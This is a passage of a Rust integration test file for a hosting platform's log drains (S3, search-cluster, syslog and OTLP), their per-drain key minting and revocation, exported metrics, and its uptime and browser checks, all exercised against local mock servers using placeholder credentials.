    async fn link(&self, kind: apps_control::model::LinkKind, r#ref: &str, to: &str, options: &apps_control::integrations::LinkOptions) -> anyhow::Result<Option<apps_control::integrations::Minted>> {
        Ok(Some(match kind {
            apps_control::model::LinkKind::Search => {
                self.seen.lock().push(format!("key {to} {ref} {}", Value::Object(options.clone())));
                apps_control::integrations::Minted { vars: vec![("ELASTICSEARCH_API_KEY".into(), "sk_append".into())], kept: "key_1".into() }
            }
            _ => {
                self.seen.lock().push(format!("key {to} {ref}"));
                apps_control::integrations::Minted { vars: vec![("AWS_ACCESS_KEY_ID".into(), "AKIAMINTED".into()), ("AWS_SECRET_ACCESS_KEY".into(), "minted-secret".into())], kept: "AKIAMINTED".into() }
            }
        }))
    }
    async fn log_stream(&self, cluster: &str, stream: &str, retention_days: u32) -> anyhow::Result<()> {
        self.seen.lock().push(format!("stream {cluster} {stream} {retention_days}d"));
        Ok(())
    }
    async fn metric_stream(&self, cluster: &str, stream: &str, retention_days: u32) -> anyhow::Result<()> {
        self.seen.lock().push(format!("metrics {cluster} {stream} {retention_days}d"));
        Ok(())
    }
    async fn unlink(&self, _kind: apps_control::model::LinkKind, _ref: &str, kept: &str) -> anyhow::Result<()> {
        let mut fails = self.revoke_fails.lock();
        if *fails > 0 {
            *fails -= 1;
            anyhow::bail!("roll search is down");
        }
        self.seen.lock().push(format!("revoked {kept}"));
        Ok(())
    }
}

/// Drains into object storage and search: an `s3` drain (Netlify's S3 drains; AWS's) PUTs each
/// batch as one NDJSON object under its prefix, signed with SigV4 by its sealed keys, which are
/// never sent as headers. Into the project's own roll storage bucket, no keys pasted in: one is
/// minted for the drain (and revoked with it). Into the project's roll search cluster (Elastic's
/// and OpenSearch's ingestion): its own data stream made with its retention, a key minted for it
/// that only appends there, lines as ECS documents through `_bulk` (`create` actions), and beside
/// it a metrics data stream the same key appends to: each environment's finished minutes and
/// each instance's go to the cluster's OTLP intake, routed there, unless the drain says `metrics:
/// false` (one made without gets its stream and a new key when it's turned on). A bucket or a
/// cluster that isn't on the project is refused.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_drain_into_the_projects_bucket_has_a_key_of_its_own() {
    let got: Arc<parking_lot::Mutex<Vec<(String, axum::http::HeaderMap, String)>>> = Default::default();
    let g = got.clone();
    let app = axum::Router::new().fallback(move |uri: axum::http::Uri, h: axum::http::HeaderMap, b: bytes::Bytes| {
        let g = g.clone();
        async move {
            g.lock().push((uri.path().to_string(), h, String::from_utf8_lossy(&b).to_string()));
            axum::Json(json!({"errors": false, "items": []}))
        }
    });
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = l.local_addr().unwrap();
    tokio::spawn(axum::serve(l, app).into_future());
    let fake = Arc::new(FakeStores { endpoint: format!("http://{at}"), seen: Mutex::new(Vec::new()), revoke_fails: Mutex::new(0) });
    let f2 = fake.clone();
    let w = world_full(|_| {}, false, move |d| d.resources = f2).await;
    let base = format!("/v1/apps/projects/{}/drains", w.project);
    // Keys pasted in: its URL names a bucket, and its headers are only its keys.
    let keys = json!({"aws-access-key-id": "AKIATESTKEY", "aws-secret-access-key": "s3cr3t-value", "aws-region": "eu-west-1"});
    for (url, headers) in [(format!("http://{at}/"), keys.clone()), (format!("http://{at}/logs"), json!({"aws-access-key-id": "AKIATESTKEY"})), (format!("http://{at}/logs"), json!({"aws-access-key-id": "a", "aws-secret-access-key": "b", "X-Other": "c"}))] {
        assert_eq!(call(&w.api, "POST", &base, Some(json!({"url": url, "format": "s3", "headers": headers}))).await.0, StatusCode::BAD_REQUEST, "{url} {headers}");
    }
    let (st, d) = call(&w.api, "POST", &base, Some(json!({"url": format!("http://{at}/logs-bucket/app"), "format": "s3", "headers": keys}))).await;
    assert_eq!(st, StatusCode::CREATED, "{d}");
    assert!(!d.to_string().contains("s3cr3t"), "{d}");
    assert_eq!(call(&w.api, "POST", &format!("{base}/{}/test", d["id"].as_str().unwrap()), None).await.1["ok"], true);
    let (path, h, _) = got.lock().last().cloned().expect("a PUT");
    assert!(path.starts_with(&format!("/logs-bucket/app/{}/", chrono::Utc::now().format("%Y/%m/%d"))) && path.ends_with(".ndjson"), "{path}");
    let auth = h["authorization"].to_str().unwrap();
    assert!(auth.starts_with("AWS4-HMAC-SHA256 Credential=AKIATESTKEY/") && auth.contains("/eu-west-1/s3/aws4_request"), "{auth}");
    assert!(!h.contains_key("aws-secret-access-key") && !h.contains_key("aws-access-key-id"), "keys sign, they're never sent");
    // The project's own bucket.
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"bucket": "logs"}))).await.0, StatusCode::BAD_REQUEST, "not on the project");
    let ws = w.apps.deps.workspace.clone().unwrap();
    ws.place(roll_workspace::Scope::All, &w.project, roll_workspace::Kind::Bucket, "logs", 0.0, 0.0).unwrap();
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"bucket": "logs", "url": "https://x.example/b"}))).await.0, StatusCode::BAD_REQUEST);
    let (st, d) = call(&w.api, "POST", &base, Some(json!({"bucket": "logs", "prefix": "apps/web"}))).await;
    assert_eq!((st, d["format"].as_str()), (StatusCode::CREATED, Some("s3")), "{d}");
    assert!(!d.to_string().contains("minted-secret"));
    let id = d["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "POST", &format!("{base}/{id}/test"), None).await.1["ok"], true);
    let (path, h, _) = got.lock().last().cloned().expect("a PUT");
    assert!(path.starts_with("/logs/apps/web/"), "{path}");
    assert!(h["authorization"].to_str().unwrap().starts_with("AWS4-HMAC-SHA256 Credential=AKIAMINTED/") && h["authorization"].to_str().unwrap().contains("/eu-central-1/s3/"));
    assert_eq!(call(&w.api, "PATCH", &format!("{base}/{id}"), Some(json!({"headers": {"aws-access-key-id": "mine", "aws-secret-access-key": "x"}}))).await.0, StatusCode::BAD_REQUEST, "its key is roll's");
    assert!(call(&w.api, "DELETE", &format!("{base}/{id}"), None).await.0.is_success());
    assert_eq!(std::mem::take(&mut *fake.seen.lock()), [format!("key drain:{} logs", w.project), "revoked AKIAMINTED".to_string()]);
    // The project's search cluster.
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"search": "logs"}))).await.0, StatusCode::BAD_REQUEST, "not on the project");
    ws.place(roll_workspace::Scope::All, &w.project, roll_workspace::Kind::Search, "logs", 0.0, 0.0).unwrap();
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"search": "logs", "url": "https://x.example"}))).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"search": "logs", "namespace": "Web-1"}))).await.0, StatusCode::BAD_REQUEST);
    let (st, d) = call(&w.api, "POST", &base, Some(json!({"search": "logs", "namespace": "web", "retention_days": 7}))).await;
    assert_eq!((st, d["format"].as_str(), d["stream"].as_str()), (StatusCode::CREATED, Some("search"), Some("logs-roll.apps-web")), "{d}");
    assert_eq!((&d["metrics"], &d["metrics_stream"]), (&json!(true), &json!("metrics-roll.apps.otel-web")), "metrics unless it says not: {d}");
    assert!(!d.to_string().contains("sk_append"), "its key isn't shown");
    // Listed, a search drain names its cluster and logs data stream; the URL-made drain neither.
    let listed = call(&w.api, "GET", &base, None).await.1;
    let search = listed.as_array().unwrap().iter().find(|x| x["id"] == d["id"]).unwrap_or_else(|| panic!("{listed}"));
    assert_eq!((&search["cluster"], &search["stream"]), (&json!("logs"), &json!("logs-roll.apps-web")), "{search}");
    assert!(!listed.to_string().contains("sk_append"), "{listed}");
    let other = listed.as_array().unwrap().iter().find(|x| x["format"] == "s3").unwrap_or_else(|| panic!("{listed}"));
    assert_eq!((other.get("cluster"), other.get("stream")), (None, None), "{other}");
    let both = |ns: &str| format!("key drain:{} logs {}", w.project, json!({"names": [format!("logs-roll.apps-{ns}"), format!("metrics-roll.apps.otel-{ns}")], "permission": "append"}));
    assert_eq!(std::mem::take(&mut *fake.seen.lock()), ["stream logs logs-roll.apps-web 7d".to_string(), "metrics logs metrics-roll.apps.otel-web 7d".to_string(), both("web")]);
    let id = d["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "POST", &format!("{base}/{id}/test"), None).await.1["ok"], true);
    // A runtime line, as an ECS document appended to the stream with the drain's key.
    let (svc, dep) = image_service(&w, "api", json!({"port": 80, "min_instances": 1})).await;
    let sid = svc["id"].as_str().unwrap();
    w.apps.logs.sink(format!("env:{sid}/production"), apps_control::logs::Stream::Stdout).line("listening on :80");
    let mut bulk = None;
    for _ in 0..200 {
        bulk = got.lock().iter().find(|(p, _, b)| p.ends_with("/_bulk") && b.contains("listening on")).cloned();
        if bulk.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    let (path, h, bulk) = bulk.unwrap_or_else(|| panic!("no bulk: {:?}", got.lock()));
    assert_eq!((path.as_str(), h["authorization"].to_str().unwrap()), ("/logs-roll.apps-web/_bulk", "ApiKey sk_append"));
    let lines: Vec<&str> = bulk.lines().collect();
    assert!(lines.chunks(2).all(|c| c[0] == r#"{"create":{}}"#), "create actions only: {bulk}");
    let doc: Value = serde_json::from_str(lines.iter().find(|l| l.contains("listening on")).unwrap()).unwrap();
    assert!(doc["@timestamp"].is_string() && doc["service"]["name"] == "api" && doc["service"]["environment"] == "production" && doc["event"]["dataset"] == "roll.apps", "{doc}");
    // Its minute and its instance's (two of the reaper's ticks on a clock an hour ahead, so the
    // instance is measured), as the meters write them: OTLP for the cluster's intake, with the
    // drain's key, the scope routing every point to the drain's own metrics stream.
    let live = w.apps.live(sid, "production");
    let ahead = Instant::now() + Duration::from_secs(3600);
    live.tick_at(ahead).await;
    live.tick_at(ahead + Duration::from_secs(10)).await;
    live.meter.lock().request(chrono::Utc::now().timestamp_millis(), 12.0, 200, 512);
    w.apps.flush_meters(true).await;
    let attrs = |v: &Value| -> BTreeMap<String, String> { v["attributes"].as_array().into_iter().flatten().map(|a| (a["key"].as_str().unwrap().to_string(), a["value"]["stringValue"].as_str().unwrap_or_default().to_string())).collect() };
    let names = |r: &Value| -> Vec<String> { r["scopeMetrics"][0]["metrics"].as_array().into_iter().flatten().map(|m| m["name"].as_str().unwrap().to_string()).collect() };
    let mut resources: Vec<Value> = Vec::new();
    for _ in 0..200 {
        let posts: Vec<_> = got.lock().iter().filter(|(p, ..)| p == "/_otlp/v1/metrics").cloned().collect();
        assert!(posts.iter().all(|(_, h, _)| h["authorization"] == "ApiKey sk_append"), "the drain's key");
        resources = posts.iter().flat_map(|(.., b)| serde_json::from_str::<Value>(b).unwrap()["resourceMetrics"].as_array().cloned().unwrap()).collect();
        if resources.iter().any(|r| names(r).iter().any(|n| n == "roll_apps_latency_p50_ms")) && resources.iter().any(|r| attrs(&r["resource"]).contains_key("roll.instance")) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    let of_env = resources.iter().find(|r| names(r).iter().any(|n| n == "roll_apps_latency_p50_ms")).unwrap_or_else(|| panic!("no minute: {resources:?}"));
    let service: BTreeMap<String, String> = [("service.name", "api"), ("deployment.environment.name", "production"), ("roll.service.id", sid)].into_iter().map(|(k, v)| (k.to_string(), v.to_string())).collect();
    assert_eq!(attrs(&of_env["resource"]), service, "the environment's minute names no instance");
    let scope: BTreeMap<String, String> = [("data_stream.dataset", "roll.apps"), ("data_stream.namespace", "web")].into_iter().map(|(k, v)| (k.to_string(), v.to_string())).collect();
    assert!(resources.iter().all(|r| attrs(&r["scopeMetrics"][0]["scope"]) == scope), "metrics-roll.apps.otel-web: {resources:?}");
    for n in ["roll_apps_requests_per_minute", "roll_apps_errors_per_minute", "roll_apps_latency_p99_ms", "roll_apps_cpu_cores", "roll_apps_memory_bytes", "roll_apps_instances"] {
        assert!(names(of_env).iter().any(|x| x == n), "{n} in {of_env}");
    }
    let of_instance = resources.iter().find(|r| attrs(&r["resource"]).contains_key("roll.instance")).unwrap_or_else(|| panic!("no instance: {resources:?}"));
    let mut instance = service.clone();
    instance.extend([("roll.deployment".to_string(), dep["id"].as_str().unwrap().to_string()), ("roll.instance".to_string(), w.fake.instances(sid)[0].0.clone())]);
    assert_eq!(attrs(&of_instance["resource"]), instance);
    let memory = of_instance["scopeMetrics"][0]["metrics"].as_array().unwrap().iter().find(|m| m["name"] == "roll_apps_instance_memory_bytes").unwrap_or_else(|| panic!("{of_instance}"));
    assert_eq!(memory["gauge"]["dataPoints"][0]["asDouble"], json!((64u64 << 20) as f64), "{memory}");
    // Off and on again changes no key; another drain's kind has no such setting.
    assert_eq!(call(&w.api, "PATCH", &format!("{base}/{id}"), Some(json!({"metrics": false}))).await.1["metrics"], false);
    assert_eq!(call(&w.api, "PATCH", &format!("{base}/{id}"), Some(json!({"metrics": true}))).await.1["metrics"], true);
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"url": "https://logs.example.com/in", "metrics": true}))).await.0, StatusCode::BAD_REQUEST);
    assert!(fake.seen.lock().is_empty(), "{:?}", fake.seen.lock());
    assert!(call(&w.api, "DELETE", &format!("{base}/{id}"), None).await.0.is_success());
    assert_eq!(std::mem::take(&mut *fake.seen.lock()), ["revoked key_1"]);
    // A drain made without metrics (as every one before them was) appends to its logs' stream
    // only; turned on, its stream is made and a key for both replaces its own.
    let (st, d) = call(&w.api, "POST", &base, Some(json!({"search": "logs", "namespace": "old", "metrics": false}))).await;
    assert_eq!((st, &d["metrics"], d.get("metrics_stream")), (StatusCode::CREATED, &json!(false), None), "{d}");
    let logs_only = format!("key drain:{} logs {}", w.project, json!({"names": ["logs-roll.apps-old"], "permission": "append"}));
    assert_eq!(std::mem::take(&mut *fake.seen.lock()), ["stream logs logs-roll.apps-old 30d".to_string(), logs_only]);
    *fake.revoke_fails.lock() = 1;
    let t = code_sql::now_ms();
    let (st, d) = call(&w.api, "PATCH", &format!("{base}/{}", d["id"].as_str().unwrap()), Some(json!({"metrics": true}))).await;
    assert_eq!((st, &d["metrics"], &d["metrics_stream"]), (StatusCode::OK, &json!(true), &json!("metrics-roll.apps.otel-old")), "{d}");
    // Its old key is retired in the same write and goes once its grace is over (batches on their
    // way, and other nodes, still hold it): from the store, so one that fails (or a restart) is
    // tried again later, until it's gone.
    assert_eq!(w.apps.retired_drain_keys_pass(t).await, 0, "not before its grace");
    let mut at = t + 60_000;
    for _ in 0..10 {
        if fake.seen.lock().len() == 3 {
            break;
        }
        w.apps.retired_drain_keys_pass(at).await;
        at += 3_600_000;
    }
    assert_eq!(*fake.revoke_fails.lock(), 0, "it failed once first");
    assert_eq!(std::mem::take(&mut *fake.seen.lock()), ["metrics logs metrics-roll.apps.otel-old 30d".to_string(), both("old"), "revoked key_1".to_string()]);
}

/// A drain in another format: syslog (RFC 5424, octet-counted, as Papertrail takes it) and OTLP
/// logs (a collector's `/v1/logs`), each with the runtime output; an OTLP drain that takes
/// `traces` and `metrics` gets the environment's spans and points too.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_log_drain_speaks_syslog_or_otlp() {
    use tokio::io::AsyncReadExt;
    let w = world().await;
    let base = format!("/v1/apps/projects/{}/drains", w.project);
    // A syslog server: what each connection sends, kept.
    let syslog = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let sys_at = syslog.local_addr().unwrap();
    let heard: Arc<parking_lot::Mutex<Vec<u8>>> = Default::default();
    let h = heard.clone();
    tokio::spawn(async move {
        while let Ok((mut c, _)) = syslog.accept().await {
            let h = h.clone();
            tokio::spawn(async move {
                let mut b = Vec::new();
                let _ = c.read_to_end(&mut b).await;
                h.lock().extend_from_slice(&b);
            });
        }
    });
    let otlp: Arc<parking_lot::Mutex<Vec<(String, axum::http::HeaderMap, Value)>>> = Default::default();
    let o = otlp.clone();
    let app = axum::Router::new().route("/{*path}", axum::routing::post(move |axum::extract::Path(path): axum::extract::Path<String>, h: axum::http::HeaderMap, b: bytes::Bytes| {
        let o = o.clone();
        async move {
            o.lock().push((path, h, serde_json::from_slice(&b).unwrap_or(Value::Null)));
            StatusCode::OK
        }
    }));
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let otlp_at = l.local_addr().unwrap();
    tokio::spawn(axum::serve(l, app).into_future());
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"url": format!("syslog://{sys_at}"), "format": "syslog", "headers": {"X-Key": "k"}}))).await.0, StatusCode::BAD_REQUEST, "a syslog server is sent no headers");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"url": "syslog+tls://logs.example.com", "format": "syslog"}))).await.0, StatusCode::BAD_REQUEST, "it names its port");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"url": format!("http://{otlp_at}/v1/logs"), "format": "gelf"}))).await.0, StatusCode::BAD_REQUEST);
    let (st, sd) = call(&w.api, "POST", &base, Some(json!({"url": format!("syslog://{sys_at}"), "format": "syslog"}))).await;
    assert_eq!((st, sd["format"].as_str()), (StatusCode::CREATED, Some("syslog")), "{sd}");
    let (st, od) = call(&w.api, "POST", &base, Some(json!({"url": format!("http://{otlp_at}/v1/logs"), "format": "otlp", "headers": {"Authorization": "Bearer t-1"}}))).await;
    assert_eq!(st, StatusCode::CREATED, "{od}");
    assert_eq!(call(&w.api, "PATCH", &format!("{base}/{}", od["id"].as_str().unwrap()), Some(json!({"format": "ndjson"}))).await.0, StatusCode::BAD_REQUEST, "a new format is a new drain");
    let test = call(&w.api, "POST", &format!("{base}/{}/test", sd["id"].as_str().unwrap()), None).await.1;
    assert_eq!((&test["ok"], &test["code"]), (&json!(true), &Value::Null), "{test}");
    // Telemetry drains (Vercel's, Heroku's): one that takes `traces` and `metrics` gets the
    // environment's spans at `…/v1/traces` and its points at `…/v1/metrics`, and no logs.
    let (st, td) = call(&w.api, "POST", &base, Some(json!({"url": format!("http://{otlp_at}/t/v1/logs"), "format": "otlp", "sources": ["traces", "metrics"]}))).await;
    assert_eq!(st, StatusCode::CREATED, "{td}");
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    visit(&w, &host(&svc["environments"][0]["url"]), "/").await;
    let mut said = String::new();
    let mut sent = Vec::new();
    for _ in 0..200 {
        said = String::from_utf8_lossy(&heard.lock()).to_string();
        sent = otlp.lock().iter().filter(|(p, ..)| p == "v1/logs").map(|(_, h, b)| (h.clone(), b.clone())).collect::<Vec<_>>();
        if said.contains("listening on") && sent.iter().any(|(_, b)| b.to_string().contains("listening on")) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    // Octet-counted RFC 5424: `<len> <14>1 <time> api production <instance> runtime - <text>`.
    let mut rest = said.as_str();
    let mut messages = Vec::new();
    while let Some((n, after)) = rest.split_once(' ') {
        let n: usize = n.parse().unwrap_or_else(|_| panic!("not octet-counted: {said:?}"));
        messages.push(&after[..n]);
        rest = &after[n..];
    }
    let m = messages.iter().find(|m| m.contains("listening on")).unwrap_or_else(|| panic!("{said:?}"));
    let parts: Vec<&str> = m.splitn(8, ' ').collect();
    assert_eq!((parts[0], parts[2], parts[3], parts[5], parts[6]), ("<14>1", "api", "production", "runtime", "-"), "{m}");
    assert!(parts[1].ends_with('Z') && parts[4].starts_with("roll-apps-"), "{m}");
    // OTLP: a resource for the service and environment, a record a line, the vendor's key sent.
    let (h, body) = sent.iter().find(|(_, b)| b.to_string().contains("listening on")).cloned().unwrap_or_else(|| panic!("{sent:?}"));
    assert_eq!((h["content-type"].to_str().unwrap(), h["authorization"].to_str().unwrap()), ("application/json", "Bearer t-1"));
    let rl = &body["resourceLogs"][0];
    let attrs: Vec<(String, String)> = rl["resource"]["attributes"].as_array().unwrap().iter().map(|a| (a["key"].as_str().unwrap().into(), a["value"]["stringValue"].as_str().unwrap().into())).collect();
    assert!(attrs.contains(&("service.name".into(), "api".into())) && attrs.contains(&("deployment.environment.name".into(), "production".into())), "{attrs:?}");
    let records = rl["scopeLogs"][0]["logRecords"].as_array().unwrap();
    assert!(records.iter().any(|r| r["body"]["stringValue"].as_str().is_some_and(|t| t.contains("listening on")) && r["timeUnixNano"].as_str().is_some_and(|t| t.len() >= 19)), "{records:?}");
    let id = svc["id"].as_str().unwrap().to_string();
    call(&w.api, "PUT", &format!("/v1/apps/services/{id}/environments/production"), Some(json!({"traces": true}))).await;
    let token = w.apps.store.trace_token(&id, "production").unwrap().unwrap();
    let post = |signal: &str, body: Value| {
        let req = Request::builder().method("POST").uri(format!("/_roll/otlp/{id}/production/{token}/v1/{signal}")).header("host", "anything.example").header("content-type", "application/json").body(Body::from(body.to_string())).unwrap();
        let public = w.public.clone();
        async move { public.oneshot(req).await.unwrap().status() }
    };
    let now = (code_sql::now_ms() as u64 * 1_000_000).to_string();
    let spans = json!({ "resourceSpans": [{ "scopeSpans": [{ "spans": [{ "traceId": "a1".repeat(16), "spanId": "b2".repeat(8), "name": "GET /items", "startTimeUnixNano": now, "endTimeUnixNano": now }] }] }] });
    let points = json!({ "resourceMetrics": [{ "scopeMetrics": [{ "metrics": [{ "name": "queue_depth", "gauge": { "dataPoints": [{ "timeUnixNano": now, "asDouble": 7.0 }] } }] }] }] });
    // The drainer reads its drains' sources now and then: sent until the tap is open.
    let mut seen = (false, false);
    for _ in 0..200 {
        assert_eq!(post("traces", spans.clone()).await, StatusCode::OK);
        assert_eq!(post("metrics", points.clone()).await, StatusCode::OK);
        tokio::time::sleep(Duration::from_millis(50)).await;
        let all = otlp.lock().clone();
        seen = (
            all.iter().any(|(p, _, v)| p == "t/v1/traces" && v.to_string().contains("GET /items") && v.to_string().contains("\"service.name\"")),
            all.iter().any(|(p, _, v)| p == "t/v1/metrics" && v["resourceMetrics"][0]["scopeMetrics"][0]["metrics"][0]["gauge"]["dataPoints"][0]["asDouble"] == 7.0),
        );
        if seen == (true, true) {
            break;
        }
    }
    assert_eq!(seen, (true, true), "{:?}", otlp.lock());
    assert!(!otlp.lock().iter().any(|(p, ..)| p == "t/v1/logs"), "no logs asked for");
}

/// Uptime checks (Cloud Monitoring's): a path GET'd through the environment's own proxy on its
/// schedule, or its real URL from outside; `fail_after` failures in a row are `check.down` once,
/// `recover_after` passes resolve it, a failing assertion fails a try, and two slow passes are
/// `check.slow` until a pass that isn't.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_uptime_check_goes_down_and_comes_back() {
    // The apps listener served for real, at its `*.localhost` name, for a check from outside.
    let listener = tokio::net::TcpListener::bind("[::]:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let w = world_with(|cfg| cfg.url_port = Some(port)).await;
    let app = w.public.clone();
    tokio::spawn(async move { axum::serve(listener, app.into_make_service_with_connect_info::<std::net::SocketAddr>()).await });
    let (svc, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    for bad in [json!([{"name": "Bad Name", "path": "/"}]), json!([{"name": "a", "path": "x"}]), json!([{"name": "a", "path": "/", "every_s": 5}]), json!([{"name": "a", "path": "/"}, {"name": "a", "path": "/b"}]), json!([{"name": "a", "path": "/", "host": "x.example"}])] {
        assert_eq!(call(&w.api, "PUT", &base, Some(json!({"checks": bad}))).await.0, StatusCode::BAD_REQUEST, "{bad}");
    }
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"checks": [{"name": "home", "path": "/", "every_s": 60}]}))).await;
    assert_eq!((st, env["checks"][0]["every_s"].as_u64(), env["check_states"][0]["up"].clone()), (StatusCode::OK, Some(60), Value::Null), "{env}");
    // Each pass a minute on (the pass runs a check that's due), its result read back.
    let t0 = code_sql::now_ms() + 3_600_000;
    let pass = |n: i64| {
        let w = &w;
        let base = base.clone();
        async move {
            w.apps.cron_pass(t0 + n * 61_000).await;
            for _ in 0..200 {
                let st = call(&w.api, "GET", &base, None).await.1["check_states"][0].clone();
                if st["last_at"].as_i64() == Some(t0 + n * 61_000) && (!st["status"].is_null() || !st["error"].is_null()) {
                    return st;
                }
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            panic!("pass {n} never came back");
        }
    };
    let up = pass(0).await;
    assert_eq!((up["up"].as_bool(), up["status"].as_u64()), (Some(true), Some(200)), "{up}");
    // It now expects what the app never answers (whichever instance answers): down after its
    // three failures in a row, and up again after two passes.
    let set = |check: Value| call(&w.api, "PUT", &base, Some(json!({"checks": [check]})));
    set(json!({"name": "home", "path": "/", "every_s": 60, "status": 299, "fail_after": 3})).await;
    for n in 1..=2 {
        let st = pass(n).await;
        assert_eq!((st["up"].as_bool(), st["failures"].as_u64()), (Some(true), Some(n as u64)), "under fail_after isn't down: {st}");
    }
    let down = pass(3).await;
    assert_eq!((down["up"].as_bool(), down["error"].as_str()), (Some(false), Some("answered 200")), "{down}");
    set(json!({"name": "home", "path": "/", "every_s": 60, "recover_after": 2})).await;
    assert_eq!(pass(4).await["up"].as_bool(), Some(false), "one pass of two");
    assert_eq!(pass(5).await["up"].as_bool(), Some(true));
    // An assertion that doesn't hold fails the try, saying which; one that does passes.
    let asserting = |path: &str| json!({"name": "home", "path": "/", "every_s": 60, "fail_after": 1, "assert": [{"header": "content-type", "matches": "json"}, {"json": "$.path", "equals": path}, {"not_contains": "\"error\""}]});
    set(asserting("/nope")).await;
    let failed = pass(6).await;
    assert_eq!((failed["up"].as_bool(), failed["error"].as_str()), (Some(false), Some(r#"assert $.path: "/" isn't "/nope""#)), "{failed}");
    set(asserting("/")).await;
    assert_eq!(pass(7).await["up"].as_bool(), Some(true));
    // Two passes in a row slower than slow_ms are slow (one isn't); the next that isn't clears it.
    set(json!({"name": "home", "path": "/sleep/300", "every_s": 60, "slow_ms": 250})).await;
    let slow: Vec<Value> = [pass(8).await["slow"].clone(), pass(9).await["slow"].clone()].into();
    assert_eq!(slow, [json!(false), json!(true)]);
    set(json!({"name": "home", "path": "/", "every_s": 60, "slow_ms": 250})).await;
    let fast = pass(10).await;
    assert_eq!((fast["up"].as_bool(), fast["slow"].as_bool()), (Some(true), Some(false)), "{fast}");
    // Each event is written a moment after its state.
    let mut ev = Value::Null;
    let of_home = |ev: &Value| ev["events"].as_array().unwrap().iter().filter(|e| e["data"]["check"] == "home").cloned().collect::<Vec<_>>();
    for _ in 0..200 {
        ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
        if of_home(&ev).iter().filter(|e| e["kind"] == "alert.resolved").count() == 3 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let kinds: Vec<(String, String)> = of_home(&ev).iter().map(|e| (e["kind"].as_str().unwrap().to_string(), e["data"]["alert"].as_str().unwrap_or("").to_string())).collect();
    let want = [("check.down", ""), ("alert.resolved", "check.down"), ("check.down", ""), ("alert.resolved", "check.down"), ("check.slow", ""), ("alert.resolved", "check.slow")];
    assert_eq!(kinds, want.map(|(k, a)| (k.to_string(), a.to_string())), "each once, then resolved: {ev}");
    // From outside (Cloud Monitoring's, Checkly's): `from: public` fetches the environment's real
    // URL over the network as a visitor's request goes; a host that isn't one of its domains is
    // refused.
    call(&w.api, "PUT", &base, Some(json!({"checks": [{"name": "home", "path": "/", "from": "public"}]}))).await;
    let up = pass(11).await;
    assert_eq!((up["up"].as_bool(), up["status"].as_u64()), (Some(true), Some(200)), "over the network: {up}");
    call(&w.api, "PUT", &base, Some(json!({"checks": [{"name": "home", "path": "/", "from": "public", "host": "not-ours.example"}]}))).await;
    let refused = pass(12).await;
    assert!(refused["error"].as_str().is_some_and(|e| e.contains("isn't one of this environment's active domains")), "{refused}");
}

/// Browser checks (Checkly's, through Vercel): a check with a Playwright script runs in roll's
/// checker image (built once) on its schedule, gets past the environment's password with its run's
/// token (which then opens nothing), and a script that throws is `check.down` saying why. A
/// preview's head runs production's browser checks once.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_browser_check_runs_its_script_past_the_password() {
    let w = world_full(|_| {}, true, |_| {}).await;
    *w.fake.check_pages.lock() = Some(w.public.clone());
    let (svc, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let script = "await page.getByRole('heading').waitFor()";
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"checks": [{"name": "home", "path": "/", "browser": script}]}))).await.0, StatusCode::BAD_REQUEST, "every 300 s at least");
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"access": {"password": "correct horse"}, "checks": [{"name": "home", "path": "/", "every_s": 300, "browser": script}]}))).await;
    assert_eq!((st, env["checks"][0]["browser"].as_str()), (StatusCode::OK, Some(script)), "{env}");
    let t0 = code_sql::now_ms() + 3_600_000;
    let pass = |n: i64| {
        let (w, base) = (&w, base.clone());
        async move {
            w.apps.cron_pass(t0 + n * 301_000).await;
            for _ in 0..300 {
                let st = call(&w.api, "GET", &base, None).await.1["check_states"][0].clone();
                if st["last_at"].as_i64() == Some(t0 + n * 301_000) {
                    return st;
                }
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            panic!("pass {n} never came back");
        }
    };
    let up = pass(0).await;
    assert_eq!((up["up"].as_bool(), up["status"].as_u64()), (Some(true), Some(200)), "past the password: {up}");
    assert_eq!(w.fake.build_trees.lock().len(), 1, "roll's checker image, built once");
    // A token opens nothing once its run is done (nor one never made).
    let h = host(&env["url"]);
    for t in ["rlc_never", "x"] {
        let req = Request::get("/").header("host", h.as_str()).header("x-roll-check", t).body(Body::empty()).unwrap();
        assert_eq!(w.public.clone().oneshot(req).await.unwrap().status(), StatusCode::UNAUTHORIZED);
    }
    // A script that throws: down after two, saying why.
    call(&w.api, "PUT", &base, Some(json!({"checks": [{"name": "home", "path": "/", "every_s": 300, "browser": "throw new Error('no heading')"}]}))).await;
    pass(1).await;
    let down = pass(2).await;
    assert_eq!((down["up"].as_bool(), down["error"].as_str()), (Some(false), Some("new Error('no heading')")), "{down}");
